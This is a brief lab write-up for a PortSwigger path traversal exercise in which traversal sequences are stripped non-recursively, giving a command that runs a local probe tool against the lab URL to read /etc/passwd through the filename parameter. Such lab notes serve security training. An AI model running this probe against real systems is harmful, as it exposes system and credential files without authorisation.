# File path traversal, traversal sequences stripped non-recursively

https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively

## Exploit

1. `python -m lib.traversal.probe <lab-url> --path /image --param filename --file /etc/passwd`
2. Read the block whose body is the `/etc/passwd` text.
